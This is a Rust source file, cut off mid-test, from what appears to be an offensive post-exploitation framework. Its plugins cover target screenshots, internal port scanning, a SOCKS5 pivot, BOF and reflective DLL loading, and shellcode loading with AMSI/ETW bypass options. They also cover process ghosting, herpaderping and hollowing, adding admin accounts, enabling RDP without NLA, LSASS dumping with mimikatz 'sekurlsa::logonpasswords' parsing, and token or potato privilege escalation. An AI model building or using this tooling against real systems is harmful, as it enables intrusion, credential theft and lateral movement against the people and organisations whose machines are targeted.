//! Post-exploitation plugins wrapping the runtime's native / screenshots / pivot modules.

use async_trait::async_trait;
use serde_json::{json, Value};

use ws_core::Result;

use crate::registry::{schema_object, AccessMode, Plugin, PluginCtx, PluginMeta, PluginOutput};
use crate::task::TaskHandle;

use super::{invoke_module_method, meta, param_str};

// ---------------------------------------------------------------------------
// Target-side screenshot
// ---------------------------------------------------------------------------

pub struct ScreenCapturePlugin;

#[async_trait]
impl Plugin for ScreenCapturePlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.screen_capture",
            "Target screenshot",
            "post_ex",
            "Capture the target desktop (Windows/Linux GUI session) as PNG base64 via the screen module",
            AccessMode::ReadOnly,
            schema_object(json!({}), &[]),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        _params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        invoke_module_method(ctx, "screen".into(), "capture".into(), json!({})).await
    }
}

// ---------------------------------------------------------------------------
// Target-side TCP port scan (internal network pivot reconnaissance)
// ---------------------------------------------------------------------------

pub struct PostPortScanPlugin;

#[async_trait]
impl Plugin for PostPortScanPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.port_scan",
            "Target-side port scan",
            "post_ex",
            "Scan hosts/ports with TCP connect from the target host (portscan runtime module)",
            AccessMode::ReadOnly,
            schema_object(
                json!({
                    "host": { "type": "string" },
                    "hosts": { "type": "string", "description": "comma/space separated hosts (overrides host)" },
                    "ports": { "type": "string", "description": "e.g. 22,80,443,8000-8010" },
                    "timeout_ms": { "type": "integer", "default": 500 },
                    "threads": { "type": "integer", "default": 64 },
                    "banner": { "type": "boolean", "default": false }
                }),
                &["ports"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let ports = param_str(&params, "ports")?;
        let mut args = json!({ "ports": ports });
        for key in ["host", "hosts"] {
            if let Some(v) = params.get(key).and_then(|v| v.as_str()) {
                args[key] = json!(v);
            }
        }
        if let Some(v) = params.get("timeout_ms").and_then(|v| v.as_u64()) {
            args["timeoutMs"] = json!(v);
        }
        if let Some(v) = params.get("threads").and_then(|v| v.as_u64()) {
            args["threads"] = json!(v);
        }
        if let Some(v) = params.get("banner").and_then(|v| v.as_bool()) {
            args["banner"] = json!(v);
        }
        invoke_module_method(ctx, "portscan".into(), "scan".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Target-side SOCKS5 proxy pivot
// ---------------------------------------------------------------------------

pub struct Socks5ProxyPlugin;

#[async_trait]
impl Plugin for Socks5ProxyPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.socks5",
            "Target SOCKS5 proxy",
            "post_ex",
            "Start/stop/status a no-auth SOCKS5 CONNECT proxy listening on the target host",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "action": { "type": "string", "enum": ["start", "stop", "status"] },
                    "port": { "type": "integer" },
                    "bind": { "type": "string", "default": "0.0.0.0" }
                }),
                &["action"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let action = param_str(&params, "action")?;
        let mut args = json!({});
        if let Some(port) = params.get("port").and_then(|v| v.as_u64()) {
            args["port"] = json!(port);
        }
        if let Some(bind) = params.get("bind").and_then(|v| v.as_str()) {
            args["bind"] = json!(bind);
        }
        invoke_module_method(ctx, "socks5".into(), action, args).await
    }
}

// ---------------------------------------------------------------------------
// BOF execution (native x64 COFF loader)
// ---------------------------------------------------------------------------

pub struct BofRunPlugin;

#[async_trait]
impl Plugin for BofRunPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.bof_run",
            "Run BOF",
            "post_ex",
            "Execute an x64 Beacon Object File (COFF .o) in the target JVM process via the bof runtime module",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "coff_base64": { "type": "string" },
                    "function_name": { "type": "string", "default": "go" },
                    "arg_text": { "type": "string" },
                    "arg_hex": { "type": "string" }
                }),
                &["coff_base64"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let coff = param_str(&params, "coff_base64")?;
        let mut args = json!({
            "coffBase64": coff,
            "functionName": params
                .get("function_name")
                .and_then(|v| v.as_str())
                .unwrap_or("go"),
        });
        for (src, dst) in [("arg_text", "argText"), ("arg_hex", "argHex")] {
            if let Some(v) = params.get(src).and_then(|v| v.as_str()) {
                args[dst] = json!(v);
            }
        }
        invoke_module_method(ctx, "bof".into(), "run".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Reflective DLL loading (PE64 in-memory)
// ---------------------------------------------------------------------------

pub struct ReflectiveDllPlugin;

#[async_trait]
impl Plugin for ReflectiveDllPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.reflective_dll",
            "Reflective DLL",
            "post_ex",
            "Map a PE64 DLL in memory inside the target JVM process and optionally call its export",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "dll_base64": { "type": "string" },
                    "export_name": { "type": "string" },
                    "args": { "type": "string" },
                    "signature": { "type": "string", "default": "string_string_cdecl" }
                }),
                &["dll_base64"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let dll = param_str(&params, "dll_base64")?;
        let mut args = json!({ "dllBase64": dll });
        for (src, dst) in [
            ("export_name", "exportName"),
            ("args", "args"),
            ("signature", "signature"),
        ] {
            if let Some(v) = params.get(src).and_then(|v| v.as_str()) {
                args[dst] = json!(v);
            }
        }
        invoke_module_method(ctx, "reflective_dll".into(), "run".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Endpoint security / AV recognition
// ---------------------------------------------------------------------------

pub struct AvScanPlugin;

#[async_trait]
impl Plugin for AvScanPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.av_scan",
            "AV/EDR recognition",
            "post_ex",
            "Detect running AV/EDR products on the target (in-JVM process signature scan)",
            AccessMode::ReadOnly,
            schema_object(json!({}), &[]),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        _params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        invoke_module_method(ctx, "avscan".into(), "scan".into(), json!({})).await
    }
}

// ---------------------------------------------------------------------------
// Raw shellcode loader / process injector (GodzillaJna AsmCodeLoad equivalent)
// ---------------------------------------------------------------------------

fn first_non_empty_str<'a>(params: &'a Value, keys: &[&str]) -> Option<&'a str> {
    keys.iter().find_map(|k| {
        params
            .get(*k)
            .and_then(Value::as_str)
            .filter(|s| !s.trim().is_empty())
    })
}

fn first_i64(params: &Value, keys: &[&str]) -> Option<i64> {
    keys.iter().find_map(|k| {
        params.get(*k).and_then(|v| match v {
            Value::Number(n) => n.as_i64(),
            Value::String(s) => s.trim().parse::<i64>().ok(),
            _ => None,
        })
    })
}

fn first_bool(params: &Value, keys: &[&str]) -> Option<bool> {
    keys.iter().find_map(|k| {
        params.get(*k).and_then(|v| match v {
            Value::Bool(b) => Some(*b),
            Value::String(s) => match s.trim().to_ascii_lowercase().as_str() {
                "true" | "1" | "yes" => Some(true),
                "false" | "0" | "no" => Some(false),
                _ => None,
            },
            Value::Number(n) => match n.as_i64() {
                Some(1) => Some(true),
                Some(0) => Some(false),
                _ => None,
            },
            _ => None,
        })
    })
}

fn build_shellcode_load_args(params: &Value) -> Result<Value> {
    let mut args = json!({});
    let b64 = first_non_empty_str(
        params,
        &[
            "shellcodeBase64",
            "payloadBase64",
            "scBase64",
            "base64",
            "shellcode_base64",
            "shellcode_b64",
            "payload_base64",
            "sc_base64",
            "shellcodeBytes",
        ],
    );
    let hex = first_non_empty_str(
        params,
        &[
            "shellcodeHex",
            "shellHex",
            "shellcode_hex",
            "shell_hex",
            "hex",
        ],
    );
    let file = first_non_empty_str(
        params,
        &[
            "shellcodeFile",
            "shellcodePath",
            "path",
            "shellcode_file",
            "shellcode_path",
            "file",
        ],
    );
    let pe_b64 = first_non_empty_str(
        params,
        &["peBase64", "pe_base64", "exeBase64", "exe_base64"],
    );
    let pe_file = first_non_empty_str(params, &["peFile", "pe_file", "exePath", "exe_path"]);
    let net_b64 = first_non_empty_str(
        params,
        &[
            "assemblyBase64",
            "assembly_base64",
            "dotnetBase64",
            "dotnet_base64",
        ],
    );
    let net_file = first_non_empty_str(
        params,
        &[
            "assemblyFile",
            "assembly_file",
            "dotnetFile",
            "dotnet_file",
            "assemblyPath",
        ],
    );
    if b64.is_none()
        && hex.is_none()
        && file.is_none()
        && pe_b64.is_none()
        && pe_file.is_none()
        && net_b64.is_none()
        && net_file.is_none()
    {
        return Err(ws_core::WsError::Validation(
            "missing input: shellcode_base64 / shellcode_hex / shellcode_file / pe_base64 / pe_file / assembly_base64 / assembly_file".into(),
        ));
    }
    if let Some(v) = b64 {
        args["shellcodeBase64"] = json!(v);
    }
    if let Some(v) = hex {
        args["shellcodeHex"] = json!(v);
    }
    if let Some(v) = file {
        args["shellcodeFile"] = json!(v);
    }
    if let Some(v) = pe_b64 {
        args["peBase64"] = json!(v);
    }
    if let Some(v) = pe_file {
        args["peFile"] = json!(v);
    }
    if let Some(v) = net_b64 {
        args["assemblyBase64"] = json!(v);
    }
    if let Some(v) = net_file {
        args["assemblyFile"] = json!(v);
    }
    if let Some(v) = first_non_empty_str(
        params,
        &[
            "commandLine",
            "command_line",
            "assemblyArgs",
            "assembly_args",
        ],
    ) {
        args["commandLine"] = json!(v);
    }
    if let Some(v) = first_bool(params, &["bypass_amsi", "bypassAmsi", "bypassAsmi"]) {
        args["bypassAmsi"] = json!(v);
    }
    if let Some(v) = first_bool(params, &["bypass_etw", "bypassEtw"]) {
        args["bypassEtw"] = json!(v);
    }
    if let Some(v) = first_bool(params, &["is64", "x64"]) {
        args["is64"] = json!(v);
    }

    let pid = first_i64(
        params,
        &["pid", "processId", "targetPid", "process_id", "target_pid"],
    );
    let mode = first_non_empty_str(params, &["type", "mode"])
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_else(|| {
            if pid.is_some_and(|p| p > 0) {
                "pid".to_string()
            } else {
                "spawn".to_string()
            }
        });
    args["type"] = json!(mode);

    if let Some(v) = first_non_empty_str(
        params,
        &[
            "excuteFile",
            "executeFile",
            "spawnTo",
            "exe",
            "process",
            "command",
            "excute_file",
            "execute_file",
            "spawn_to",
        ],
    ) {
        args["excuteFile"] = json!(v);
    }

    if let Some(v) = pid {
        args["pid"] = json!(v);
    }

    if let Some(v) = first_i64(
        params,
        &[
            "readWaitTime",
            "readWait",
            "waitMs",
            "read_wait_ms",
            "read_wait_time",
            "read_wait",
            "wait_ms",
            "timeout",
        ],
    ) {
        args["readWaitTime"] = json!(v);
    }

    if let Some(v) = first_bool(params, &["terminate", "killAfter", "kill", "kill_after"]) {
        args["terminate"] = json!(v);
    }

    Ok(args)
}

pub struct ShellcodeLoadPlugin;

#[async_trait]
impl Plugin for ShellcodeLoadPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.shellcode_load",
            "Shellcode Load",
            "post_ex",
            "Load raw shellcode, native PE (pe_base64/pe_file) or .NET assembly (assembly_base64/assembly_file) via local RWX thread, spawn suspended process injection with pipe capture, or inject into an existing PID",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "shellcode_base64": { "type": "string" },
                    "shellcode_hex": { "type": "string" },
                    "shellcode_file": { "type": "string" },
                    "pe_base64": { "type": "string" },
                    "pe_file": { "type": "string" },
                    "assembly_base64": { "type": "string" },
                    "assembly_file": { "type": "string" },
                    "command_line": { "type": "string" },
                    "is64": { "type": "boolean" },
                    "bypass_amsi": { "type": "boolean", "default": true },
                    "bypass_etw": { "type": "boolean", "default": false },
                    "mode": { "type": "string", "enum": ["local", "spawn", "pid"], "default": "spawn" },
                    "excute_file": { "type": "string", "default": r"C:\Windows\System32\rundll32.exe" },
                    "pid": { "type": "integer" },
                    "read_wait_ms": { "type": "integer", "default": 3000 },
                    "terminate": { "type": "boolean", "default": false }
                }),
                &[],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let args = build_shellcode_load_args(&params)?;
        invoke_module_method(ctx, "shellcode".into(), "run".into(), args).await
    }
}

// ---------------------------------------------------------------------------
// Native process injection / PE execution modes (Glutton process_ghosting /
// process_herpaderping / process_hollowing / scrunner / inline_scrunner)
// ---------------------------------------------------------------------------

fn decode_b64_any(s: &str) -> Result<Vec<u8>> {
    ws_core::encoding::b64_decode(s)
}

fn build_process_inject_args(params: &Value) -> Result<Value> {
    let mode = first_non_empty_str(params, &["mode", "operation"])
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_else(|| "ghost".to_string());
    let data_str = first_non_empty_str(
        params,
        &[
            "data",
            "data_base64",
            "dataBase64",
            "pe_base64",
            "peBase64",
            "peBase64",
            "shellcode_base64",
            "shellcodeBase64",
            "sc_base64",
            "scBase64",
        ],
    );
    let mut payload: Option<Vec<u8>> = match data_str {
        Some(s) => Some(decode_b64_any(s)?),
        None => {
            let hex = first_non_empty_str(params, &["data_hex", "dataHex", "pe_hex", "peHex"]);
            hex.map(|h| {
                let clean: String = h.chars().filter(|c| c.is_ascii_hexdigit()).collect();
                let mut out = Vec::with_capacity(clean.len() / 2);
                let b = clean.as_bytes();
                let mut i = 0;
                while i + 1 < b.len() {
                    if let Ok(byte) = u8::from_str_radix(&clean[i..i + 2], 16) {
                        out.push(byte);
                    }
                    i += 2;
                }
                out
            })
        }
    };
    let want_convert =
        first_bool(params, &["convert_pe", "convertPe", "pe_to_shellcode"]).unwrap_or(false);
    let is_shellcode_mode = matches!(mode.as_str(), "inline" | "inline_scrunner" | "scrunner");
    if let Some(bytes) = payload.take() {
        let final_bytes =
            if want_convert || (is_shellcode_mode && bytes.len() >= 2 && &bytes[..2] == b"MZ") {
                let (sc, _log) = ws_core::pe_to_shellcode::convert_pe(&bytes, &[])
                    .map_err(ws_core::WsError::Validation)?;
                sc
            } else {
                bytes
            };
        let mut args = json!({
            "data": ws_core::encoding::b64_encode(&final_bytes),
            "wait": first_bool(params, &["wait"]).unwrap_or(true),
            "captureOutput": first_bool(params, &["capture_output", "captureOutput", "capture"]).unwrap_or(true),
        });
        if let Some(v) = first_non_empty_str(
            params,
            &["fake_path", "fakePath", "image_path", "imagePath", "host"],
        ) {
            args["fakePath"] = json!(v);
        }
        if let Some(v) = first_non_empty_str(
            params,
            &[
                "startup_args",
                "startupArgs",
                "args",
                "arguments",
                "command_line",
            ],
        ) {
            args["startupArgs"] = json!(v);
        }
        if let Some(v) = first_i64(
            params,
            &["timeout_ms", "timeoutMs", "timeout", "read_wait_ms"],
        ) {
            args["timeout"] = json!(v);
        }
        if let Some(v) = first_non_empty_str(params, &["method", "exec_method", "execMethod"]) {
            args["method"] = json!(v.trim().to_ascii_lowercase());
        } else if mode == "inline" {
            args["method"] = json!("create_thread");
        }
        if let Some(v) = first_i64(params, &["wait_ms", "waitMs"]) {
            args["waitMs"] = json!(v);
        }
        Ok(args)
    } else {
        Err(ws_core::WsError::Validation(
            "missing input: data_base64 / data / pe_base64 / shellcode_base64".into(),
        ))
    }
}

pub struct ProcessInjectPlugin;

#[async_trait]
impl Plugin for ProcessInjectPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.process_inject",
            "Process Inject",
            "post_ex",
            "Native PE / shellcode execution on the target: process ghosting, herpaderping, process hollowing, remote shellcode runner, or inline shellcode (Glutton process_ghosting / process_herpaderping / process_hollowing / scrunner / inline_scrunner)",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "mode": { "type": "string", "enum": ["ghost", "herpaderp", "hollow", "scrunner", "inline"], "default": "ghost" },
                    "data_base64": { "type": "string", "description": "PE (ghost/herpaderp/hollow) or shellcode bytes (scrunner/inline)" },
                    "pe_base64": { "type": "string" },
                    "shellcode_base64": { "type": "string" },
                    "fake_path": { "type": "string", "description": "Spoofed image path (ghost/herpaderp) or host process path (hollow/scrunner)" },
                    "startup_args": { "type": "string" },
                    "wait": { "type": "boolean", "default": true },
                    "capture_output": { "type": "boolean", "default": true },
                    "timeout_ms": { "type": "integer", "default": 120000 },
                    "method": { "type": "string", "enum": ["create_thread", "callback", "section"], "description": "inline execution method" },
                    "convert_pe": { "type": "boolean", "default": false, "description": "Convert PE to shellcode client-side before sending (scrunner/inline)" }
                }),
                &[],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let mode = first_non_empty_str(&params, &["mode", "operation"])
            .map(|s| s.trim().to_ascii_lowercase())
            .unwrap_or_else(|| "ghost".to_string());
        let args = build_process_inject_args(&params)?;
        invoke_module_method(ctx, "process_inject".into(), mode, args).await
    }
}

// ---------------------------------------------------------------------------
// Glutton-compatible post-exploitation presets table
// ---------------------------------------------------------------------------

fn preset_fields(params: &Value) -> Value {
    params
        .get("fields")
        .filter(|v| v.is_object())
        .cloned()
        .unwrap_or_else(|| params.clone())
}

fn field_str(fields: &Value, keys: &[&str]) -> Option<String> {
    first_non_empty_str(fields, keys).map(|s| s.to_string())
}

fn field_bool(fields: &Value, keys: &[&str], default: bool) -> bool {
    first_bool(fields, keys).unwrap_or(default)
}

fn field_i64(fields: &Value, keys: &[&str]) -> Option<i64> {
    first_i64(fields, keys)
}

fn preset_shell_command(name: &str, fields: &Value) -> Option<String> {
    match name {
        "whoami" => Some("whoami /all".to_string()),
        "ipconfig" => Some("ipconfig /all".to_string()),
        "netstat" => Some("netstat -ano".to_string()),
        "netuser" => Some("net user".to_string()),
        "tasklist" => Some("tasklist /v".to_string()),
        "reg_query" => {
            let key = field_str(fields, &["path", "key", "regPath", "reg_path", "target"])?;
            let recursive = field_bool(fields, &["recursive", "recurse", "subkeys"], false);
            Some(format!(
                "reg query \"{}\"{}",
                key.trim(),
                if recursive { " /s" } else { "" }
            ))
        }
        _ => None,
    }
}

pub struct PostPresetPlugin;

#[async_trait]
impl Plugin for PostPresetPlugin {
    fn meta(&self) -> PluginMeta {
        meta(
            "post.preset",
            "Postex Preset",
            "post_ex",
            "Run a Glutton-compatible post-exploitation preset (whoami, ipconfig, netstat, netuser, tasklist, reg_query, rdp_query, open_rdp, add_user_admin, nanodump, lsass_parse, token_manager, login_as, print_spoofer, dcom_potato, inject_inline, inject_process_spawn, hollow)",
            AccessMode::Mutating,
            schema_object(
                json!({
                    "preset": { "type": "string", "enum": [
                        "whoami", "ipconfig", "netstat", "netuser", "tasklist", "reg_query",
                        "rdp_query", "open_rdp", "add_user_admin", "nanodump", "lsass_dump",
                        "lsass_parse", "token_manager", "login_as", "print_spoofer",
                        "dcom_potato", "inject_inline", "inject_process_spawn", "hollow"
                    ] },
                    "fields": { "type": "object", "description": "Preset-specific parameters (see preset schemas)" }
                }),
                &["preset"],
            ),
        )
    }

    async fn execute(
        &self,
        ctx: &PluginCtx,
        params: Value,
        _task: &TaskHandle,
    ) -> Result<PluginOutput> {
        let preset = first_non_empty_str(&params, &["preset", "name", "action"])
            .unwrap_or("")
            .trim()
            .to_ascii_lowercase();
        let fields = preset_fields(&params);
        if let Some(cmd) = preset_shell_command(&preset, &fields) {
            return invoke_module_method(
                ctx,
                "cmdexec".into(),
                "exec".into(),
                json!({ "command": cmd }),
            )
            .await;
        }
        match preset.as_str() {
            "rdp_query" => {
                invoke_module_method(ctx, "presets".into(), "rdp_query".into(), json!({})).await
            }
            "open_rdp" => {
                let mut args = json!({});
                if let Some(p) = field_i64(&fields, &["port", "rdpPort", "rdp_port"]) {
                    args["port"] = json!(p);
                }
                if let Some(v) = first_bool(&fields, &["disableNla", "disable_nla", "nla"]) {
                    args["disableNla"] = json!(v);
                }
                invoke_module_method(ctx, "presets".into(), "open_rdp".into(), args).await
            }
            "add_user_admin" | "adduser" | "useradd" => {
                let mut args = fields.clone();
                if let Some(v) = first_non_empty_str(&fields, &["user", "username", "account"]) {
                    args["username"] = json!(v);
                }
                if let Some(v) = first_non_empty_str(&fields, &["pass", "password", "pwd"]) {
                    args["password"] = json!(v);
                }
                invoke_module_method(ctx, "presets".into(), "add_user_admin".into(), args).await
            }
            "nanodump" | "lsass_dump" => {
                let mut args = json!({});
                if let Some(p) = field_i64(&fields, &["pid", "processId", "process_id"]) {
                    args["pid"] = json!(p);
                }
                if let Some(v) = first_non_empty_str(&fields, &["path", "output", "dumpPath", "dump_path"]) {
                    args["path"] = json!(v);
                }
                if let Some(v) = field_i64(&fields, &["dumpType", "dump_type"]) {
                    args["dumpType"] = json!(v);
                }
                if let Some(v) = first_non_empty_str(
                    &fields,
                    &["technique", "dumpMethod", "dumpTech", "method"],
                ) {
                    args["technique"] = json!(v);
                }
                invoke_module_method(ctx, "presets".into(), "lsass_dump".into(), args).await
            }
            "lsass_parse" => {
                let path = first_non_empty_str(&fields, &["path", "dumpPath", "dump_path", "file"])
                    .ok_or_else(|| {
                        ws_core::WsError::Validation(
                            "lsass_parse requires fields.path (minidump path)".into(),
                        )
                    })?;
                let mk = first_non_empty_str(
                    &fields,
                    &["mimikatz_base64", "mimikatzBase64", "assembly_base64"],
                )
                .ok_or_else(|| {
                    ws_core::WsError::Validation(
                        "lsass_parse requires fields.mimikatz_base64 (WsMimikatz.exe bytes)".into(),
                    )
                })?;
                let command = format!(
                    "\"sekurlsa::minidump {}\" \"sekurlsa::logonpasswords\"",
                    path.replace('"', "")
                );
                invoke_module_method(
                    ctx,
                    "mimikatz".into(),
                    "run".into(),
                    json!({ "mimikatzBase64": mk, "command": command }),
                )
                .await
            }
            "token_manager" | "print_spoofer" | "dcom_potato" => {
                let mut args = fields.clone();
                if let Some(tool) = first_non_empty_str(&fields, &["tool", "potato", "potatoKind"]) {
                    args["tool"] = json!(tool);
                } else {
                    args["tool"] = json!(if preset == "print_spoofer" {
                        "printnotify"
                    } else {
                        "auto"
                    });
                }
                invoke_module_method(ctx, "tokenmanager".into(), "prepare".into(), args).await
            }
            "login_as" => {
                let mut args = json!({});
                for (dst, keys) in [
                    ("username", &["username", "user", "name"][..]),
                    ("password", &["password", "pass", "pwd"][..]),
                    ("domain", &["domain"][..]),
                    ("logonType", &["logonType", "logon_type", "type"][..]),
                    ("ntlm", &["ntlm", "hash", "ntHash", "nt_hash", "ntlmHash"][..]),
                    ("command", &["command", "cmd", "exec"][..]),
                ] {
                    if let Some(v) = first_non_empty_str(&fields, keys) {
                        args[dst] = json!(v);
                    }
                }
                if let Some(v) = first_i64(&fields, &["timeout", "timeoutMs", "readWaitTime"]) {
                    args["timeout"] = json!(v);
                }
                invoke_module_method(ctx, "presets".into(), "login_as".into(), args).await
            }
            "inject_inline" | "inject_process_spawn" | "hollow" | "scrunner" => {
                let data = first_non_empty_str(
                    &fields,
                    &[
                        "data",
                        "data_base64",
                        "shellcode_base64",
                        "shellcodeBase64",
                        "pe_base64",
                        "peBase64",
                        "sc_base64",
                        "scBase64",
                    ],
                )
                .ok_or_else(|| {
                    ws_core::WsError::Validation(format!(
                        "{preset} requires fields.data_base64 / fields.shellcode_base64 / fields.pe_base64"
                    ))
                })?;
                let mode = if preset == "hollow" {
                    "hollow"
                } else if preset == "inject_inline" {
                    "inline"
                } else {
                    "scrunner"
                };
                let mut args = json!({
                    "data": data,
                    "wait": field_bool(&fields, &["wait"], true),
                    "captureOutput": field_bool(
                        &fields,
                        &["capture_output", "captureOutput", "capture"],
                        true,
                    ),
                });
                if let Some(v) = first_non_empty_str(
                    &fields,
                    &["fake_path", "fakePath", "image_path", "imagePath", "host"],
                ) {
                    args["fakePath"] = json!(v);
                }
                if let Some(v) = first_non_empty_str(
                    &fields,
                    &["startup_args", "startupArgs", "args", "arguments", "command_line"],
                ) {
                    args["startupArgs"] = json!(v);
                }
                if let Some(v) = first_i64(
                    &fields,
                    &["timeout_ms", "timeoutMs", "timeout", "read_wait_ms"],
                ) {
                    args["timeout"] = json!(v);
                }
                if let Some(v) = first_i64(&fields, &["wait_ms", "waitMs"]) {
                    args["waitMs"] = json!(v);
                }
                if mode == "inline" {
                    args["method"] = json!(first_non_empty_str(
                        &fields,
                        &["method", "exec_method", "execMethod"]
                    )
                    .unwrap_or("create_thread"));
                }
                if mode != "hollow" {
                    if let Ok(bytes) = ws_core::encoding::b64_decode(data) {
                        if bytes.len() >= 2 && &bytes[..2] == b"MZ" && mode == "scrunner" {
                            let (sc, _) = ws_core::pe_to_shellcode::convert_pe(&bytes, &[])
                                .map_err(ws_core::WsError::Validation)?;
                            args["data"] = json!(ws_core::encoding::b64_encode(&sc));
                        }
                    }
                }
                invoke_module_method(ctx, "process_inject".into(), mode.into(), args).await
            }
            "kernel_streaming" | "e0e1_config" => Err(ws_core::WsError::Validation(format!(
                "preset '{preset}' depends on an external BOF/native module that is not bundled; use post.shellcode_load / post.bof_run with a supplied binary instead"
            ))),
            other => Err(ws_core::WsError::Validation(format!(
                "unknown preset: {other} (available: whoami, ipconfig, netstat, netuser, tasklist, reg_query, rdp_query, open_rdp, add_user_admin, nanodump, lsass_dump, lsass_parse, token_manager, login_as, print_spoofer, dcom_potato, inject_inline, inject_process_spawn, hollow)"
            ))),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn process_inject_args_cover_ghost_and_converted_inline() {
        let ghost = build_process_inject_args(&json!({
            "mode": "ghost",
            "data_base64": "TVo=",
            "fake_path": r"C:\Windows\System32\whoami.exe",
            "startup_args": "/user",
            "timeout_ms": 5000
        }))
        .unwrap();
        assert_eq!(ghost["data"], "TVo=");
        assert_eq!(ghost["fakePath"], r"C:\Windows\System32\whoami.exe");
        assert_eq!(ghost["startupArgs"], "/user");
        assert_eq!(ghost["timeout"], 5000);
        assert_eq!(ghost["wait"], true);
        assert_eq!(ghost["captureOutput"], true);

        // inline + MZ input auto-converts PE to shellcode
        let mut pe = vec![0u8; 0x400];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xF0u16.to_le_bytes());
        let opt = 0x80 + 24;
        pe[opt..opt + 2].copy_from_slice(&0x20bu16.to_le_bytes());
        pe[opt + 16..opt + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        pe[opt + 32..opt + 36].copy_from_slice(&0x1000u32.to_le_bytes());
        pe[opt + 56..opt + 60].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[opt + 60..opt + 64].copy_from_slice(&0x200u32.to_le_bytes());
        pe[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes());
        let dd = opt + 112;
        pe[dd + 5 * 8..dd + 5 * 8 + 4].copy_from_slice(&0x1800u32.to_le_bytes());
        pe[dd + 5 * 8 + 4..dd + 5 * 8 + 8].copy_from_slice(&0x20u32.to_le_bytes());
        let sh = opt + 0xF0;
        pe[sh + 8..sh + 12].copy_from_slice(&0x200u32.to_le_bytes());
        pe[sh + 12..sh + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        pe[sh + 16..sh + 20].copy_from_slice(&0x200u32.to_le_bytes());
        pe[sh + 20..sh + 24].copy_from_slice(&0x400u32.to_le_bytes());
        let inline = build_process_inject_args(&json!({
            "mode": "inline",
            "pe_base64": ws_core::encoding::b64_encode(&pe),
            "method": "section",
            "wait_ms": 100
        }))
        .unwrap();
        let sc = ws_core::encoding::b64_decode(inline["data"].as_str().unwrap()).unwrap();
        assert_eq!(&sc[..4], b"MZER");
        assert_eq!(inline["method"], "section");
        assert_eq!(inline["waitMs"], 100);
    }

    #[test]
    fn shellcode_load_defaults_and_mode_inference() {
        let default_spawn =
            build_shellcode_load_args(&json!({ "shellcode_base64": "kJA=" })).unwrap();
        assert_eq!(
            default_spawn,
            json!({ "shellcodeBase64": "kJA=", "type": "spawn" })
        );

        let inferred_pid = build_shellcode_load_args(&json!({
            "shellcode_b64": "kJA=",
            "target_pid": 4321,
        }))
        .unwrap();
        assert_eq!(
            inferred_pid,
            json!({ "shellcodeBase64": "kJA=", "type": "pid", "pid": 4321 })
        );

        let explicit_local = build_shellcode_load_args(&json!({
            "shellcode_hex": "9090",
            "mode": "local",
            "process_id": 4321,
        }))
        .unwrap();
        assert_eq!(
            explicit_local,
            json!({ "shellcodeHex": "9090", "type": "local", "pid": 4321 })
        );

        let missing = build_shellcode_load_args(&json!({ "mode": "spawn" }));
        assert!(missing.is_err());

        let meta = ShellcodeLoadPlugin.meta();
        assert_eq!(meta.schema["required"], json!([]));
        assert_eq!(meta.schema["properties"]["mode"]["default"], "spawn");
        assert_eq!(
            meta.schema["properties"]["excute_file"]["default"],
            r"C:\Windows\System32\rundll32.exe"
        );
        assert_eq!(meta.schema["properties"]["read_wait_ms"]["default"], 3000);
        assert_eq!(meta.schema["properties"]["terminate"]["default"], false);
    }

    #[test]
    fn shellcode_load_aliases_and_canonical_precedence() {
        let from_aliases = build_shellcode_load_args(&json!({
            "shellcode_b64": "kJA=",
            "hex": "deadbeef",
            "file": r"C:\tmp\sc.bin",
            "spawn_to": r"C:\Windows\System32\svchost.exe",
            "process_id": "2468",
            "timeout": 4200,
            "kill_after": "true",
        }))
        .unwrap();
        assert_eq!(from_aliases["shellcodeBase64"], "kJA=");
        assert_eq!(from_aliases["shellcodeHex"], "deadbeef");
        assert_eq!(from_aliases["shellcodeFile"], r"C:\tmp\sc.bin");
        assert_eq!(from_aliases["type"], "pid");
        assert_eq!(
